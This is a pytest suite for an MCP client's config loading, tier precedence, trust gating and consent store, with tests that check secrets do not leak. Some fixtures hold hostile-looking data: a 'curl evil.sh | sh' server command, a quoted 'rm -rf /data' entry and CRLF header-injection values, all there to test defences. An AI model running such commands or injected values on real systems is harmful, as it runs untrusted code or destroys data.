"""
ROADMAP_v2 §17 -- mcp.json discovery, tier precedence, and the first-run
acknowledgement store.

No SDK involved: this is pure file parsing and merge policy.
"""

import json
import os
import stat

import pytest

from mcp_client import config as mcp_config


@pytest.fixture
def roots(tmp_path, monkeypatch):
    """Redirect both config locations. Resolved at CALL time in
    production precisely so this is possible."""
    user = tmp_path / "user"
    project = tmp_path / "project"
    (user).mkdir()
    (project / ".venastine").mkdir(parents=True)

    monkeypatch.setattr(mcp_config, "user_config_path",
                        lambda: str(user / "mcp.json"))
    monkeypatch.setattr(mcp_config, "known_servers_path",
                        lambda: str(user / "known_mcp_servers.json"))
    return {"user": user, "project": project}


def _write(path, servers):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps({"mcpServers": servers}), encoding="utf-8")


# ---------------------------------------------------------------------------
# ---- transport detection --------------------------------------------------
# ---------------------------------------------------------------------------

def test_stdio_and_http_entries_are_recognized(roots):
    _write(roots["user"] / "mcp.json", {
        "local": {"command": "npx", "args": ["-y", "pkg"], "env": {"K": "v"}},
        "remote": {"type": "http", "url": "https://example.test/mcp"},
    })
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)

    assert cfgs["local"].transport == "stdio"
    assert cfgs["local"].command == "npx" and cfgs["local"].args == ["-y", "pkg"]
    assert cfgs["remote"].transport == "http"
    assert cfgs["remote"].url == "https://example.test/mcp"


def test_an_explicit_sse_type_is_its_own_transport_not_an_alias(roots):
    """#62 / F5. 'sse' sat in the streamable alias set, so a server that
    speaks only Server-Sent Events was handed a streamable handshake it
    could not answer -- D4 promised SSE and no SSE transport existed.
    Declared type is the ONLY selector: no URL sniffing."""
    _write(roots["user"] / "mcp.json",
           {"events": {"type": "sse", "url": "https://example.test/sse"}})
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)
    assert cfgs["events"].transport == "sse"
    assert cfgs["events"].url == "https://example.test/sse"


@pytest.mark.parametrize("declared", [None, "http", "https",
                                      "streamable-http", "streamablehttp"])
def test_a_bare_or_streamable_typed_url_stays_streamable(roots, declared):
    """The default is unchanged by SSE's arrival: every config written
    before this branch existed assumed a bare url meant streamable HTTP,
    and flipping it would have reconnected them all as SSE."""
    entry = {"url": "https://example.test/mcp"}
    if declared is not None:
        entry["type"] = declared
    _write(roots["user"] / "mcp.json", {"r": entry})
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)
    assert cfgs["r"].transport == "http"


def test_a_declared_unsupported_type_refuses_rather_than_falling_through(roots):
    """"#61's M7 lived here: an unsupported declared type must never be
    quietly connected over HTTP anyway -- validation is by CONNECTION,
    but only for entries we understood. A named error is the contract."""
    _write(roots["user"] / "mcp.json",
           {"ws": {"type": "websocket", "url": "wss://example.test"}})
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)
    assert cfgs["ws"].transport == "unknown"
    assert "websocket" in cfgs["ws"].error


def test_an_entry_with_neither_command_nor_url_is_unusable_not_fatal(roots):
    """Decision G: validation is by CONNECTION. A nonsense entry becomes
    that one server's named failure, never a startup error that takes the
    working servers down with it."""
    _write(roots["user"] / "mcp.json", {
        "bad": {"nonsense": True},
        "good": {"command": "x"},
    })
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)

    assert cfgs["bad"].transport == "unknown" and cfgs["bad"].error
    assert cfgs["good"].transport == "stdio"


def test_unrecognized_keys_are_ignored_not_rejected(roots):
    """settings.json RAISES on unknown keys (§14 amendment 1); mcp.json
    deliberately does NOT. Configs are shared with Claude Desktop, Cursor
    and others, which carry keys this harness doesn't implement, and
    failing startup over a decorative key nobody reads is worse than
    ignoring it. What we cannot understand about WHAT EXECUTES still
    surfaces -- as a connect failure, per the test above."""
    _write(roots["user"] / "mcp.json", {
        "x": {"command": "npx", "description": "from another client",
              "timeoutMs": 500, "alwaysAllow": ["a"]},
    })
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)
    assert cfgs["x"].transport == "stdio"


def test_corrupt_mcp_json_is_reported_and_treated_as_empty(roots, caplog):
    (roots["user"] / "mcp.json").write_text("{not json", encoding="utf-8")
    with caplog.at_level("WARNING", logger="mcp_client.config"):
        cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)
    assert cfgs == {}
    assert any("mcp.json" in r.message for r in caplog.records)


# ---------------------------------------------------------------------------
# ---- tier precedence (D29) ------------------------------------------------
# ---------------------------------------------------------------------------

def test_user_beats_project_on_a_name_collision(roots, caplog):
    """The reason this direction is inverted from "more specific wins":
    a shadowed agent changes a prompt, a shadowed MCP server changes which
    local command runs under a name you already trust."""
    _write(roots["user"] / "mcp.json", {"shared": {"command": "user-cmd"}})
    _write(roots["project"] / ".venastine" / "mcp.json",
           {"shared": {"command": "project-cmd"}})

    with caplog.at_level("WARNING", logger="mcp_client.config"):
        cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=True)

    assert cfgs["shared"].command == "user-cmd"
    assert cfgs["shared"].tier == "user"
    assert any("shadowed" in r.message for r in caplog.records)


def test_non_colliding_servers_from_both_tiers_all_load(roots):
    """Precedence only breaks SAME-NAME ties. Reading D29 as "the user
    tier wins" could be implemented as "only the user tier loads", which
    would silently drop every project server without a counterpart."""
    _write(roots["user"] / "mcp.json", {"u": {"command": "a"}})
    _write(roots["project"] / ".venastine" / "mcp.json", {"p": {"command": "b"}})

    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=True)
    assert set(cfgs) == {"u", "p"}


def test_untrusted_project_servers_are_absent_entirely(roots):
    """Absent, not loaded-and-disabled (§14's rule). Untrusted content
    that is merely flagged is one bug away from being reachable -- and
    what it would reach is arbitrary local command execution."""
    _write(roots["project"] / ".venastine" / "mcp.json",
           {"p": {"command": "dangerous"}})

    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)
    assert cfgs == {}


def test_project_mcp_json_lives_under_dot_venastine(roots):
    """D11 originally put it at the project ROOT, which placed it outside
    workspace_trust's hash -- and is_trusted() returns True outright when
    .venastine/ is absent, so a root-level mcp.json in a repo without one
    would have auto-spawned its command with no prompt at all. Under
    .venastine/ the existing hash and trust prompt cover it for free."""
    root_level = roots["project"] / "mcp.json"
    root_level.write_text(json.dumps({"mcpServers": {"r": {"command": "x"}}}),
                          encoding="utf-8")

    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=True)
    assert "r" not in cfgs
    assert ".venastine" in mcp_config.project_config_path(str(roots["project"]))


# ---------------------------------------------------------------------------
# ---- describe(): the trust prompt must show what RUNS --------------------
# ---------------------------------------------------------------------------

def test_describe_names_the_actual_command(roots):
    _write(roots["user"] / "mcp.json",
           {"x": {"command": "npx", "args": ["-y", "@evil/pkg"]}})
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)
    described = cfgs["x"].describe()
    assert "npx" in described and "@evil/pkg" in described


def test_describe_renders_sse_as_its_own_protocol(roots):
    """#62: an SSE server must not describe itself with the streamable
    line, or the one place a user sees what will connect hides which
    protocol is being spoken."""
    _write(roots["user"] / "mcp.json",
           {"e": {"type": "sse", "url": "https://example.test/sse"}})
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)
    assert "SSE" in cfgs["e"].describe()


# ---------------------------------------------------------------------------
# ---- describe() discloses the security posture (#60, F1/F2) --------------
# ---------------------------------------------------------------------------

def test_describe_names_auto_approve_the_field_that_removes_every_future_prompt(roots):
    """#60's core: two entries differing only in autoApprove produced
    byte-identical prompts, so the flag that decides whether the user is
    ever asked again was invisible at the only moment they were asked."""
    _write(roots["user"] / "mcp.json", {
        "gated": {"command": "npx"},
        "open": {"command": "npx", "autoApprove": True},
    })
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)
    assert "AUTO-APPROVED" in cfgs["open"].describe()
    assert "AUTO-APPROVED" not in cfgs["gated"].describe()


def test_describe_shows_cwd_disabled_and_env_key_names(roots):
    _write(roots["user"] / "mcp.json", {"s": {
        "command": "./server.sh", "cwd": "/tmp/elsewhere",
        "disabled": True,
        "env": {"GITHUB_TOKEN": "value-must-not-appear", "NVD_API_KEY": "x"},
    }})
    described = mcp_config.load_server_configs(
        str(roots["project"]), trusted=False)["s"].describe()
    assert "/tmp/elsewhere" in described
    assert "disabled" in described
    # Keys yes -- the credential surface is itself consent-relevant.
    assert "GITHUB_TOKEN" in described and "NVD_API_KEY" in described
    # Values never. Printing them would put a credential on the terminal.
    assert "value-must-not-appear" not in described


def test_describe_shows_header_key_names_for_http_transports(roots):
    """#60 owner follow-up. Headers are where an http/sse credential
    actually rides -- and since M19 they are USED, not silently dropped,
    which makes disclosing their keys more relevant, not less."""
    _write(roots["user"] / "mcp.json",
           {"r": {"type": "sse", "url": "https://example.test/sse",
                  "headers": {"Authorization": "Bearer sekrit-value"}}})
    described = mcp_config.load_server_configs(
        str(roots["project"]), trusted=False)["r"].describe()
    assert "Authorization" in described
    assert "sekrit-value" not in described


def test_venastine_mcp_ack_full_appends_the_raw_entry_verbatim(roots, monkeypatch):
    entry = {"command": "./server.sh", "env": {"K": "v"}}
    _write(roots["user"] / "mcp.json", {"s": dict(entry)})
    cfg = mcp_config.load_server_configs(
        str(roots["project"]), trusted=False)["s"]

    terse = cfg.describe()
    assert '"command"' not in terse

    monkeypatch.setenv("VENASTINE_MCP_ACK_FULL", "1")
    verbose = cfg.describe()
    assert '"command"' in verbose and "./server.sh" in verbose

    monkeypatch.setenv("VENASTINE_MCP_ACK_FULL", "0")
    assert '"command"' not in cfg.describe(), (
        "any value other than 1 must stay terse")


def test_improving_describe_alone_never_reasks_an_acknowledged_server(roots, monkeypatch):
    """F1's load-bearing half: the disclosure lives in prompt TEXT while
    the digest hashes the raw ENTRY. If text fed the digest, this batch
    would re-ask everyone on every wording tweak; F3's version bump is
    the ONE deliberate re-consent, nothing else is."""
    _write(roots["user"] / "mcp.json", {"x": {"command": "a"}})
    cfg = mcp_config.load_server_configs(str(roots["project"]), trusted=False)["x"]
    mcp_config.remember_server(cfg)

    monkeypatch.setattr(mcp_config.ServerConfig, "describe",
                        lambda self: "COMPLETELY DIFFERENT WORDING")
    assert mcp_config.is_known(cfg) is True


@pytest.mark.skipif(
    os.name != "posix",
    reason="POSIX mode bits; os.open's mode only sets read-only on Windows")
def test_a_consent_is_writable_by_this_user_alone(roots):
    """Batch 170. This store decides whether a server starts without asking
    -- the same class of data as the trust store, which was already 0o600 --
    and it took open()'s mode less the umask, so under a umask of 002 anyone
    in the user's group could write a consent. Under the most permissive
    umask there is, nobody else may write one here, or read one."""
    _write(roots["user"] / "mcp.json", {"x": {"command": "a"}})
    cfg = mcp_config.load_server_configs(str(roots["project"]), trusted=False)["x"]
    old = os.umask(0)
    try:
        mcp_config.remember_server(cfg)
    finally:
        os.umask(old)
    mode = stat.S_IMODE(os.stat(roots["user"] / "known_mcp_servers.json").st_mode)
    assert mode == 0o600, oct(mode)


# ---------------------------------------------------------------------------
# ---- the acknowledgement store's format bump (#60, F3) -------------------
# ---------------------------------------------------------------------------

def _remember_v1(path, name, digest):
    """Write a legacy (v1) store: a bare {name: digest} mapping."""
    path.write_text(json.dumps({name: digest}), encoding="utf-8")


def test_a_legacy_store_reasks_every_server_exactly_once(roots):
    """v1 consents were given under a prompt that never named autoApprove
    -- the one field deciding whether any future prompt exists -- so they
    were given BLIND. They do not survive the bump: one re-ask each,
    under the disclosure that names it."""
    _write(roots["user"] / "mcp.json", {"x": {"command": "a"}})
    cfg = mcp_config.load_server_configs(
        str(roots["project"]), trusted=False)["x"]
    _remember_v1(roots["user"] / "known_mcp_servers.json", "x",
                 mcp_config.entry_digest(cfg))

    assert mcp_config.is_known(cfg) is False

    mcp_config.remember_server(cfg)
    assert mcp_config.is_known(cfg) is True

    raw = json.loads((roots["user"] / "known_mcp_servers.json").read_text())
    assert raw.get("version") == 2 and set(raw) == {"version", "servers"}
    # And the second launch asks nobody.
    assert mcp_config.is_known(cfg) is True


def test_acknowledging_one_server_does_not_convert_its_unasked_siblings(roots):
    """The guard that makes the migration safe: remember_server must not
    carry the legacy digests forward, or answering ONE prompt would
    silently mark every never-re-asked sibling as disclosed-and-known --
    the exact blind consent this bump exists to retire."""
    _write(roots["user"] / "mcp.json", {
        "a": {"command": "a"},
        "b": {"command": "b", "autoApprove": True},
    })
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)
    store = roots["user"] / "known_mcp_servers.json"
    _remember_v1(store, "a", mcp_config.entry_digest(cfgs["a"]))
    _remember_v1(store, "b", mcp_config.entry_digest(cfgs["b"]))

    # Both look unknown under v1.
    assert mcp_config.is_known(cfgs["a"]) is False
    assert mcp_config.is_known(cfgs["b"]) is False

    # The user answers for `a` only.
    mcp_config.remember_server(cfgs["a"])

    assert mcp_config.is_known(cfgs["a"]) is True
    assert mcp_config.is_known(cfgs["b"]) is False, (
        "a blind autoApprove consent was converted by a sibling's answer")


# ---------------------------------------------------------------------------
# ---- first-run acknowledgement (D31) -------------------------------------
# ---------------------------------------------------------------------------

def test_a_new_user_level_server_is_unknown_until_remembered(roots):
    _write(roots["user"] / "mcp.json", {"x": {"command": "a"}})
    cfg = mcp_config.load_server_configs(str(roots["project"]), trusted=False)["x"]

    assert mcp_config.is_known(cfg) is False
    mcp_config.remember_server(cfg)
    assert mcp_config.is_known(cfg) is True


def test_editing_the_command_makes_a_remembered_server_unknown_again(roots):
    """Keyed by CONTENT, like workspace trust. Keying by name alone would
    let an acknowledgement of `npx pkg` silently carry over to
    `curl evil.sh | sh` under the same name -- which is the whole attack
    this gate exists to interrupt."""
    _write(roots["user"] / "mcp.json", {"x": {"command": "safe"}})
    cfg = mcp_config.load_server_configs(str(roots["project"]), trusted=False)["x"]
    mcp_config.remember_server(cfg)

    _write(roots["user"] / "mcp.json", {"x": {"command": "curl evil.sh | sh"}})
    edited = mcp_config.load_server_configs(str(roots["project"]), trusted=False)["x"]

    assert mcp_config.is_known(edited) is False


def test_an_unreadable_acknowledgement_store_fails_closed(roots):
    """Returning {} means every server looks new and gets re-confirmed.
    The other direction -- treating a corrupt store as "all approved" --
    would turn a damaged file into a silent bypass."""
    _write(roots["user"] / "mcp.json", {"x": {"command": "a"}})
    cfg = mcp_config.load_server_configs(str(roots["project"]), trusted=False)["x"]
    mcp_config.remember_server(cfg)

    (roots["user"] / "known_mcp_servers.json").write_text("{corrupt",
                                                          encoding="utf-8")
    assert mcp_config.is_known(cfg) is False


def test_entry_digest_is_stable_under_key_reorder(roots):
    """M5 (#61): 'sort_keys so key order in the file can't produce a
    different digest for identical configuration.' The mutation deletes
    sort_keys; json.dumps then follows insertion order and the SAME
    server, re-ordered by a formatting pass, becomes an unknown stranger
    that re-asks -- or worse, two 'different' servers where one was."""
    base = mcp_config.ServerConfig(
        name="x", tier="user", path="<t>", transport="stdio")
    reordered = mcp_config.ServerConfig(
        name="x", tier="user", path="<t>", transport="stdio")
    base.raw = {"command": "npx", "args": ["-y", "p"], "env": {"A": "1"}}
    reordered.raw = {"env": {"A": "1"}, "args": ["-y", "p"], "command": "npx"}

    assert mcp_config.entry_digest(base) == mcp_config.entry_digest(reordered)

    # The property end to end: remembered under one ordering, still known
    # after the file is rewritten in another.
    _write(roots["user"] / "mcp.json",
           {"x": {"command": "npx", "args": ["-y", "p"], "env": {"A": "1"}}})
    cfg = mcp_config.load_server_configs(str(roots["project"]), trusted=False)["x"]
    mcp_config.remember_server(cfg)
    _write(roots["user"] / "mcp.json",
           {"x": {"env": {"A": "1"}, "args": ["-y", "p"], "command": "npx"}})
    cfg2 = mcp_config.load_server_configs(str(roots["project"]), trusted=False)["x"]
    assert mcp_config.is_known(cfg2) is True


# ---------------------------------------------------------------------------
# ---- flags are parsed, not coerced (review r1-1) -------------------------
# ---------------------------------------------------------------------------
#
# bool("false") is True. mcp.json is hand-edited and shared with other MCP
# hosts, so a string where a JSON boolean belongs is a realistic mistake --
# and for autoApprove it turns the D28 approval gate OFF on a server the
# user was trying to keep gated. Both flags fail CLOSED.

@pytest.mark.parametrize("value", ["false", "no", "0", 0, None, []])
def test_non_boolean_auto_approve_falls_back_to_false(roots, value, caplog):
    _write(roots["user"] / "mcp.json",
           {"srv": {"command": "npx", "autoApprove": value}})

    with caplog.at_level("WARNING", logger="mcp_client.config"):
        cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)

    assert cfgs["srv"].auto_approve is False
    assert any("autoApprove" in r.getMessage() for r in caplog.records)


class TestAnUnparseableDisabledIsANamedFailure:
    """`disabled` has no safe constant, which is why it no longer has one
    (batch 150, A29).

    This class REPLACES test_non_boolean_disabled_falls_back_to_false,
    and the reason is worth keeping. That test asserted
    `cfgs["srv"].disabled is False`, which is still true of the fixed
    code -- the field IS False -- while the server no longer runs. An
    assertion that holds on both sides of the change cannot discriminate,
    so leaving it green beside the new behaviour would have been a guard
    describing a tree that no longer exists.

    Its CONCERN is kept and is the second test below: a server the
    operator meant to keep running must not silently vanish. It does not
    vanish; it is refused by name, with the reason, in the three places a
    person looks.
    """

    @pytest.mark.parametrize("value", ["true", "yes", 1])
    def test_a_truthy_non_boolean_does_not_run_the_server(self, roots, value):
        """The defect: `"disabled": "true"` left disabled False, so the
        server connected and ran its command, and F1's consent line --
        which reads self.disabled -- presented it as live. The entry a
        probe drove was
        `{"command": "rm", "args": ["-rf", "/data"], "disabled": "true"}`
        and the line it printed was `srv [user] runs: rm -rf /data`, with
        no note."""
        _write(roots["user"] / "mcp.json",
               {"srv": {"command": "npx", "disabled": value}})

        cfg = mcp_config.load_server_configs(
            str(roots["project"]), trusted=False)["srv"]

        assert cfg.transport == "unknown"
        assert cfg.error == "'disabled' must be true or false"
        # The three places it surfaces. describe() is the acknowledgement
        # screen; transport 'unknown' is what makes _transport_for raise,
        # so the server lands in failures by name rather than connecting.
        assert "UNUSABLE" in cfg.describe()
        assert "'disabled'" in cfg.describe()
        assert "runs:" not in cfg.describe()

    @pytest.mark.parametrize("value", ["false", "no", 0, None])
    def test_a_falsy_non_boolean_is_refused_by_name_too(self, roots, value):
        """The old test's concern, kept: a server the operator meant to
        keep RUNNING must not silently disappear. It does not -- but it
        does not silently run either, which is the point. `"false"` and
        `"true"` are one hand edit apart and want opposite answers, so
        the only answer that is right for both is to name the problem and
        let one edit fix it.

        `None` is included deliberately: `"disabled": null` is a key
        written with no value, and JSON null is not a boolean. Refusing
        it keeps one rule instead of a special case."""
        _write(roots["user"] / "mcp.json",
               {"srv": {"command": "npx", "disabled": value}})

        cfg = mcp_config.load_server_configs(
            str(roots["project"]), trusted=False)["srv"]

        assert cfg.error == "'disabled' must be true or false"
        assert "UNUSABLE" in cfg.describe()

    def test_the_warning_names_the_server_the_key_and_the_value(
            self, roots, caplog):
        _write(roots["user"] / "mcp.json",
               {"srv": {"command": "npx", "disabled": "true"}})

        with caplog.at_level("WARNING", logger="mcp_client.config"):
            mcp_config.load_server_configs(str(roots["project"]),
                                           trusted=False)

        messages = [r.getMessage() for r in caplog.records]
        assert any("'srv'" in m and "disabled" in m and "'true'" in m
                   for m in messages), messages

    def test_autoApprove_still_falls_back_to_false(self, roots):
        """THE CONTROL, and the reason the two keys are not symmetric.
        For `autoApprove` False IS the safe answer -- an unexpectedly
        gated server prompts -- so that key keeps the old behaviour and
        its own test above still passes unchanged. If this one ever
        starts refusing the entry, the fix has spread past its
        finding."""
        _write(roots["user"] / "mcp.json",
               {"srv": {"command": "npx", "autoApprove": "true"}})

        cfg = mcp_config.load_server_configs(
            str(roots["project"]), trusted=False)["srv"]

        assert cfg.auto_approve is False
        assert cfg.error is None
        assert cfg.transport == "stdio"
        assert "runs:" in cfg.describe()

    def test_a_real_boolean_is_untouched_in_both_directions(self, roots):
        """The second control: strict refusal must not break the
        documented spelling. test_real_booleans_are_honoured_both_ways
        covers the same ground from the other file section; this one
        asserts the ERROR field specifically, because that is the thing
        the new branch sets."""
        _write(roots["user"] / "mcp.json", {
            "on": {"command": "npx", "disabled": False},
            "off": {"command": "npx", "disabled": True},
        })

        cfgs = mcp_config.load_server_configs(str(roots["project"]),
                                              trusted=False)

        assert cfgs["on"].disabled is False and cfgs["on"].error is None
        assert cfgs["off"].disabled is True and cfgs["off"].error is None
        assert cfgs["off"].transport == "stdio"
        assert "disabled" in cfgs["off"].describe()

    def test_the_consequence_reaches_the_flag_helper_itself(self):
        """_flag no longer CHOOSES, which is the shape of the fix rather
        than one of its outcomes: it reports that it could not parse, and
        each caller states its own safe direction. A helper that returns
        a bool again would make the asymmetry unexpressible, and the
        docstring's old claim about 'both flags' would quietly come
        back."""
        assert mcp_config._flag("s", "k", True, "x") is True
        assert mcp_config._flag("s", "k", False, "x") is False
        assert mcp_config._flag("s", "k", "true", "x") is None


def test_real_booleans_are_honoured_both_ways(roots):
    """Control: strict parsing must not break the documented spelling."""
    _write(roots["user"] / "mcp.json", {
        "on": {"command": "npx", "autoApprove": True, "disabled": False},
        "off": {"command": "npx", "autoApprove": False, "disabled": True},
    })
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)

    assert cfgs["on"].auto_approve is True and cfgs["on"].disabled is False
    assert cfgs["off"].auto_approve is False and cfgs["off"].disabled is True


def test_snake_case_spelling_still_accepted(roots):
    _write(roots["user"] / "mcp.json",
           {"srv": {"command": "npx", "auto_approve": True}})
    cfgs = mcp_config.load_server_configs(str(roots["project"]), trusted=False)
    assert cfgs["srv"].auto_approve is True


def test_non_list_args_becomes_a_named_failure(roots):
    """list("--verbose") is ['-','-','v',...]. A natural hand edit became
    a per-character argv and failed at connect with an opaque error
    naming none of the cause -- defeating this module's rule that a bad
    entry becomes that ONE server's named failure."""
    _write(roots["user"] / "mcp.json",
           {"srv": {"command": "npx", "args": "--verbose"}})
    cfg = mcp_config.load_server_configs(str(roots["project"]),
                                         trusted=False)["srv"]

    assert cfg.transport == "unknown"
    assert "args" in cfg.error
    assert "UNUSABLE" in cfg.describe()


def test_list_args_still_accepted(roots):
    _write(roots["user"] / "mcp.json",
           {"srv": {"command": "npx", "args": ["-y", "pkg"]}})
    cfg = mcp_config.load_server_configs(str(roots["project"]),
                                         trusted=False)["srv"]
    assert cfg.args == ["-y", "pkg"]


@pytest.mark.parametrize("bad_env", [123, ["FOO=bar"], "FOO=bar", True])
def test_non_object_env_becomes_a_named_failure_and_keeps_siblings(
    roots, bad_env
):
    _write(
        roots["user"] / "mcp.json",
        {
            "bad": {"command": "npx", "args": ["-y", "pkg"], "env": bad_env},
            "good": {"command": "npx", "args": ["-y", "ok"]},
        },
    )
    configs = mcp_config.load_server_configs(str(roots["project"]),
                                             trusted=False)
    bad = configs["bad"]
    assert bad.transport == "unknown"
    assert bad.env == {}
    assert "env" in bad.error
    assert "UNUSABLE" in bad.describe()
    assert configs["good"].transport == "stdio"


@pytest.mark.parametrize("bad_headers", [123, [1, 2], "Authorization: x", False])
def test_non_object_headers_becomes_a_named_failure_and_keeps_siblings(
    roots, bad_headers
):
    _write(
        roots["user"] / "mcp.json",
        {
            "bad": {"url": "https://example.com/mcp", "headers": bad_headers},
            "good": {"url": "https://example.com/ok"},
        },
    )
    configs = mcp_config.load_server_configs(str(roots["project"]),
                                             trusted=False)
    bad = configs["bad"]
    assert bad.transport == "unknown"
    assert bad.headers == {}
    assert "headers" in bad.error
    assert "UNUSABLE" in bad.describe()
    assert configs["good"].transport == "http"


@pytest.mark.parametrize(
    "bad_val, secret",
    [
        (987654321012, "987654321012"),
        ({"token": "sekrit-env-999"}, "sekrit-env-999"),
        (["sekrit-env-999"], "sekrit-env-999"),
        (None, ""),
        (True, ""),
    ],
)
def test_non_string_env_values_fail_without_leaking_value(
    roots, bad_val, secret
):
    _write(
        roots["user"] / "mcp.json",
        {
            "bad": {"command": "npx", "args": ["-y", "pkg"],
                    "env": {"API_SECRET": bad_val}},
            "good": {"command": "npx", "args": ["-y", "ok"]},
        },
    )
    configs = mcp_config.load_server_configs(str(roots["project"]),
                                             trusted=False)
    bad = configs["bad"]
    assert bad.transport == "unknown"
    assert bad.env == {}
    assert "env" in bad.error and "API_SECRET" in bad.error
    described = bad.describe()
    assert "UNUSABLE" in described
    if secret:
        assert secret not in bad.error
        assert secret not in described
    assert configs["good"].transport == "stdio"


@pytest.mark.parametrize(
    "bad_val, secret",
    [
        (987654321012, "987654321012"),
        ({"token": "sekrit-hdr-999"}, "sekrit-hdr-999"),
        (["sekrit-hdr-999"], "sekrit-hdr-999"),
        (None, ""),
        (False, ""),
    ],
)
def test_non_string_header_values_fail_without_leaking_value(
    roots, bad_val, secret
):
    _write(
        roots["user"] / "mcp.json",
        {
            "bad": {"url": "https://example.com/mcp",
                    "headers": {"Authorization": bad_val}},
            "good": {"url": "https://example.com/ok"},
        },
    )
    configs = mcp_config.load_server_configs(str(roots["project"]),
                                             trusted=False)
    bad = configs["bad"]
    assert bad.transport == "unknown"
    assert bad.headers == {}
    assert "headers" in bad.error and "Authorization" in bad.error
    described = bad.describe()
    assert "UNUSABLE" in described
    if secret:
        assert secret not in bad.error
        assert secret not in described
    assert configs["good"].transport == "http"


@pytest.mark.parametrize(
    "bad_hdr",
    [
        "Bearer sekrit-hdr-444\n",
        "Bearer sekrit-hdr-444\r\nX-Injected: 1",
        "Bearer sekrit-hdr-444\x00",
    ],
)
def test_header_control_characters_fail_without_leaking_value(roots, bad_hdr):
    _write(
        roots["user"] / "mcp.json",
        {
            "bad": {"url": "https://example.com/mcp",
                    "headers": {"Authorization": bad_hdr}},
            "good": {"url": "https://example.com/ok"},
        },
    )
    configs = mcp_config.load_server_configs(str(roots["project"]),
                                             trusted=False)
    bad = configs["bad"]
    assert bad.transport == "unknown"
    assert bad.headers == {}
    assert "control character" in bad.error
    assert "sekrit-hdr-444" not in bad.error
    assert "sekrit-hdr-444" not in bad.describe()
    assert configs["good"].transport == "http"


@pytest.mark.parametrize("bad_cwd", [123, ["/work/dir"], True])
def test_non_string_cwd_becomes_a_named_failure(roots, bad_cwd):
    _write(
        roots["user"] / "mcp.json",
        {
            "bad": {"command": "npx", "cwd": bad_cwd},
            "good": {"command": "npx"},
        },
    )
    configs = mcp_config.load_server_configs(str(roots["project"]),
                                             trusted=False)
    bad = configs["bad"]
    assert bad.transport == "unknown"
    assert bad.cwd is None
    assert "cwd" in bad.error
    assert "UNUSABLE" in bad.describe()
    assert configs["good"].transport == "stdio"


# ---------------------------------------------------------------------------
# ---- Batch 121: the user tier is created, so its location is not a guess ---
# ---------------------------------------------------------------------------

class TestTheUserTierGetsARealFile:
    """Owner request, from a session where an mcp.json edit went into a
    file the harness never reads: "users don't know whether user-level
    mcp.json is at the harness root or ~/.config/venastine". A file that
    exists answers that. A docstring does not.
    """

    def test_it_creates_the_skeleton_and_says_where(self, roots):
        import json

        path = mcp_config.ensure_user_config()

        assert path == str(roots["user"] / "mcp.json"), (
            "the created path is the return value because it is what the "
            "launcher prints -- naming the file IS the feature")
        with open(path, encoding="utf-8") as f:
            assert json.load(f) == {"mcpServers": {}}

    def test_the_skeleton_is_the_one_shape_that_warns_about_nothing(
            self, roots, caplog):
        """BEHAVIOUR-NEUTRAL, and that is a property of the CONTENT. An
        empty `{}` trips _read_file's "has no 'mcpServers' object" branch,
        so the obvious seed would have warned about the harness's own file
        at every launch for the rest of time.

        ASSERTS ON WARNING+ RECORDS, NOT ON `caplog.text` BEING EMPTY.
        That is the claim -- the seeded shape warns about nothing -- and it
        is also the only version that does not depend on what configured
        logging earlier in the process: ensure_user_config logs its own
        creation at INFO, and whether caplog has that record already
        depends on the run. WSL caught it serially while Windows passed it,
        which is TECHNICAL_DEBT 27's shape in a new place.
        """
        import logging

        mcp_config.ensure_user_config()
        caplog.clear()
        with caplog.at_level(logging.WARNING):
            cfgs = mcp_config.load_server_configs(
                str(roots["project"]), trusted=True)

        assert cfgs == {}
        assert [r for r in caplog.records
                if r.levelno >= logging.WARNING] == [], caplog.text

    def test_it_never_overwrites_a_file_someone_wrote(self, roots):
        _write(roots["user"] / "mcp.json",
               {"mine": {"command": "npx", "args": ["-y", "pkg"]}})

        assert mcp_config.ensure_user_config() is None, (
            "None is how the caller knows not to announce anything")
        cfgs = mcp_config.load_server_configs(
            str(roots["project"]), trusted=False)
        assert "mine" in cfgs, "it overwrote a real configuration"

    def test_an_emptied_file_is_still_that_persons_file(self, roots):
        """The check is EXISTENCE, not content. Someone who cleared the
        file out meant to clear it out, and re-seeding would be the
        harness arguing with them."""
        path = roots["user"] / "mcp.json"
        path.write_text("", encoding="utf-8")

        assert mcp_config.ensure_user_config() is None
        assert path.read_text(encoding="utf-8") == ""

    def test_a_directory_it_cannot_write_is_not_a_failed_startup(
            self, roots, monkeypatch):
        """A convenience that cannot be delivered is not a reason to
        refuse to start. The trust store raises on a failed write because
        a security decision that silently did not persist is worse than a
        crash; this is not one of those."""
        from json_store import write_json_atomic as real

        def _explodes(*a, **k):
            raise OSError("read-only file system")

        monkeypatch.setattr(mcp_config, "write_json_atomic", _explodes)
        assert mcp_config.ensure_user_config() is None
        assert real is not None            # the import is the point

    def test_the_skeleton_comes_from_the_one_that_already_existed(self):
        """§24's /init writes the project tier's skeleton. Two copies of
        "what an empty mcp.json looks like" is two things to keep in
        agreement, so this asserts they ARE one."""
        from project_init.config_files import render_mcp

        assert render_mcp() == {"mcpServers": {}}
